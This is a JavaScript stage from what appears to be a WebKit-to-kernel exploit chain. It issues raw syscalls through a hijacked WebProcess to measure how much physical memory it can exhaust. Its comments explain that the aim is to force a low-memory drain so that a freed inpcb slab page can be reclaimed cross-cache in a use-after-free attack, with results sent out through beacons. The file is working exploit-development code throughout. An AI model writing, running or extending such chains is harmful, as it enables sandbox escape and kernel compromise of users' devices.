// S1 cross-cache feasibility GATE — WebProcess physical-memory ceiling.
// The game sandbox capped anon mmap+touch at ~416 MB (too small for vm_lowmem on 16 GB -> keg_drain
// never fires -> S1 cross-cache infeasible, per finding-s1-cap62-attack.md). This measures whether the
// WebKit WebProcess can consume MORE (multi-GB) physical, which would make vm_lowmem reachable and
// unlock the controlled cross-cache reclaim of the freed udpp2p inpcb slab page.
//
// Method (consumes REAL physical, not just address space): open /dev/zero, then per chunk
//   mmap(anon,CHUNK) -> read(/dev/zero, buf, CHUNK)   [read writes CHUNK zero bytes -> faults every page]
// Chunk 0 is also mlock()'d to test whether wiring is available (a cheaper pressure lever if ungated).
// Ceiling = last chunk where mmap succeeded AND read returned CHUNK. No beacon at all => the WebProcess
// OOM'd mid-sweep (ceiling below the total). Start conservative at 512 MB (just past the 416 MB game cap).
// Beacons: MEMCEIL.  Lint: ./lint.sh net_memceil.js

const SYS_MMAP = 0x1dd, SYS_READ = 0x3, SYS_OPEN = 0x5, SYS_MLOCK = 0xcb;
const MC_PROT_RW = 0x3;                  // PROT_READ|PROT_WRITE
const MC_MAP = MAP_PRIVATE | MAP_ANONYMOUS; // 0x1002
const MC_NOFD = 0xffffffffffffffffn;     // -1
const CHUNK = 0x8000000n;                // 128 MB per chunk
const N = 32;                            // 32 * 128MB = 4 GB (find the budget ceiling)

function mc_sc(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

let mc = null;

function poc_run() {
  const path = alloc_string('/dev/zero');
  const calls = [];
  const push = (c) => { calls.push(c); return calls.length - 1; };  // returned index; result slot = index+1 (getpid at 0)
  const zopen = mc_sc(SYS_OPEN, [path, 0, 0]); zopen.socket = true;   // its fd -> arg0 of every {fd:true} read
  const i_zopen = push(zopen);

  const mmIdx = [], rdIdx = [];
  let i_ml0 = -1;
  for (let i = 0; i < N; i++) {
    const mm = mc_sc(SYS_MMAP, [0, CHUNK, MC_PROT_RW, MC_MAP, MC_NOFD, 0]);
    const rd = mc_sc(SYS_READ, [0, 0, CHUNK]); rd.fd = true;          // arg0=zfd(socket), arg1=buf(forward), arg2=CHUNK
    mm.forward = [{ to: rd, arg: 1 }];
    const ml = (i === 0) ? mc_sc(SYS_MLOCK, [0, CHUNK]) : null;       // chunk-0 wiring test
    if (ml) mm.forward.push({ to: ml, arg: 0 });
    mmIdx.push(push(mm));
    rdIdx.push(push(rd));
    if (ml) i_ml0 = push(ml);
  }

  mc = { i_zopen, mmIdx, rdIdx, i_ml0, chunk: Number(CHUNK), n: N };
  return calls;
}

function mc_i32(slot) { return stage_view.getInt32(RESULT_OFF + slot * 8, true); }
function mc_u64(slot) { return stage_view.getBigUint64(RESULT_OFF + slot * 8, true); }

function poc_main() {
  if (!mc) { beacon('MEMCEIL', 'state missing'); flush_beacons(); return; }
  const slot = (idx) => idx + 1;
  const zfd = mc_i32(slot(mc.i_zopen));
  const ml0 = mc.i_ml0 >= 0 ? mc_i32(slot(mc.i_ml0)) : -99;
  const chunkMB = mc.chunk / 1048576;

  let lastGood = -1, firstFail = -1;
  const detail = [];
  for (let i = 0; i < mc.n; i++) {
    const addr = mc_u64(slot(mc.mmIdx[i]));
    const rd = mc_i32(slot(mc.rdIdx[i]));
    const mmFail = addr > 0xffffffffffff0000n;
    const rdOk = rd === (mc.chunk | 0) || BigInt(rd >>> 0) === CHUNK;  // read returned full CHUNK
    const ok = !mmFail && (rd > 0);
    if (ok) lastGood = i; else if (firstFail < 0) firstFail = i;
    if (i < 3 || !ok) detail.push(`c${i}:mmap=0x${addr.toString(16).slice(-10)} read=${rd}${rdOk ? '(full)' : ''}`);
  }
  const reachedMB = (lastGood + 1) * chunkMB;

  beacon('MEMCEIL', `zfd=${zfd} mlock(chunk0)=${ml0} chunk=${chunkMB}MB N=${mc.n} -> reached ~${reachedMB}MB (lastGood=${lastGood} firstFail=${firstFail})`);
  flush_beacons();
  beacon('MEMCEIL', `detail: ${detail.join(' | ')}`);
  flush_beacons();
  let v;
  if (zfd < 0) v = `/dev/zero open FAILED (zfd=${zfd}); read-fault unavailable. If mlock(chunk0)=0, pivot to an mlock-only sweep; else find another fault syscall.`;
  else if (reachedMB >= mc.n * chunkMB) v = `ALL ${mc.n * chunkMB}MB faulted cleanly -> WebProcess EXCEEDS the 416MB game cap. Bump N toward multi-GB to find the real ceiling / vm_lowmem onset.`;
  else v = `ceiling ~${reachedMB}MB (firstFail chunk ${firstFail}). Compare vs 416MB game cap; this bounds vm_lowmem reachability for S1 cross-cache.`;
  beacon('MEMCEIL', `VERDICT ${v}`);
  flush_beacons();
}
